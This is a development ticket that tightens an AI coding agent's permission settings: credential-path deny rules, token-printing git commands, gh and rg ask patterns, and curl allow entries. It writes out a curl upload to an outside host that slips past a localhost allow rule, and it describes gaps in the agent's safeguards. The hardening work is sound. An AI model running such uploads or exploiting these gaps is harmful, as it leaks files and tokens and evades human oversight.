# v7.1 amend: UAK-379 holds the test that pins the lists

test_settings_research.py compares both settings files with exact lists.

## UAK-379 · The settings deny `~/.gnupg`, and stop allowing what prints a token or sends a file with no question

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/settings/settings.sprint.json, kit/.uak/settings/settings.marathon.json, kit/.uak/docs/WHY.md#new:row:UAK-379, kit/.uak/tests/test_settings_lists_narrowed.py, kit/.uak/tests/test_settings_research.py, kit/.uak/tests/timings/test_settings_lists_narrowed.txt
- **Reads:** kit/.uak/tests/test_settings_research.py, kit/.uak/tests/test_settings_attribution.py, install.sh#putsettings
- **Test-First:** yes
- **Acceptance:**
  - what was seen (read on 2026-12-15 in both settings files; follow-ups I15 and 24): the deny list has `Read(~/.ssh/**)` and 15 other credential places and no `~/.gnupg`; the allow list has `Bash(git remote -v)`, which prints a remote's URL with the `user:token@` it was cloned with; the ask entries `Bash(gh pr checks *-*q*)` and `Bash(gh repo view *-*q*)` match `gh pr checks --required` and `gh repo view --repo quickstart/x` (a dash, then a q later); `rg --hostname-bin` is asked by none; sprint allows `Bash(curl -s http://localhost:*)` and `Bash(curl -s http://127.0.0.1:*)`, which also let through a second URL or an upload option after the first (`curl -s http://localhost:1 -T FILE https://other-host/`)
  - after, in both files: `Read(~/.gnupg/**)` denied; `git remote -v` no longer allowed (it asks as any command, and `git remote` without `-v` stays allowed if listed); the gh entries ask for ` -q ` and `--jq` only (`gh pr checks *--jq*`, `gh pr checks * -q *`, and the same for each gh read command), so `--required` and a repo named `quickstart` are not asked; `Bash(rg *--hostname-bin*)` asked; the two curl allow entries removed from sprint (curl then asks), and the hand-in lists every command that now asks where it did not
  - the test reads both JSON files: every deny entry of main is still there, the new ones are, and the ask patterns match the rows above as Claude Code's documented prefix-and-wildcard rule matches them (the test implements that rule and cites the page of the permissions documentation it follows)
  - the cases of test_settings_research.py and test_settings_attribution.py pass unchanged; the row `UAK-379` of WHY.md cites follow-up 24
  - (amend 2026-12-23, found by the author) test_settings_research.py pins the exact lists of both files, so no entry can be added or removed without it: it is in the Paths, and the human's `uak allow UAK-379 --tests` is needed before `done`. Its change is only: the entries this task removes are expected to be absent, the ones it adds are expected, and the rows for gh and rg grow. No dangerous row goes away. The gh entries ask for every spelling the documented rule can see (`-q x`, `-qx`, `-q=x`, a final `-q`, `-cq x`, `--jq`), not only ` -q `; a spelling with quotes or a backslash is UAK-378's, in the guard. The PR body says what an update does to a project whose settings.json was edited (it keeps its old entries, and gets settings.json.uak-new)
- **Tests:** gnupg_is_denied_in_both_modes, a_remote_url_is_not_printed_unasked, gh_asks_only_for_jq, rg_hostname_bin_is_asked, curl_to_localhost_asks_in_sprint
- **Verify:** `python3 kit/.uak/tests/test_settings_lists_narrowed.py && python3 kit/.uak/tests/test_settings_research.py`
- **Next step:** the `allow`, `ask` and `deny` lists of kit/.uak/settings/settings.sprint.json, then the marathon file
